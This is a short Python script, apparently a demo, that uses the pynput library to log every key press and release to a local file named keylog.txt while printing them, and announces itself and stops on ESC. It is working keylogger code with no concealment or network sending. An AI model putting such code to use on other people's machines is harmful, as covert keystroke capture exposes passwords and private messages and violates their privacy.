from pynput import keyboard
import time

def on_press(key):
    with open('keylog.txt', 'a') as f:
        try:
            f.write(f'alphanumeric key {key.char} pressed\n')
            print(f'alphanumeric key {key.char} pressed')
        except AttributeError:
            f.write(f'special key {key} pressed\n')
            print(f'special key {key} pressed')

def on_release(key):
    with open('keylog.txt', 'a') as f:
        f.write(f'{key} released\n')
        print(f'{key} released')

    if key == keyboard.Key.esc:
        print("Listener stopped")
        return False

listener = keyboard.Listener(
    on_press=on_press,
    on_release=on_release)

listener.start()

print("Keylogger started... Press keys (ESC to stop)")

while listener.is_alive():
    time.sleep(0.1)
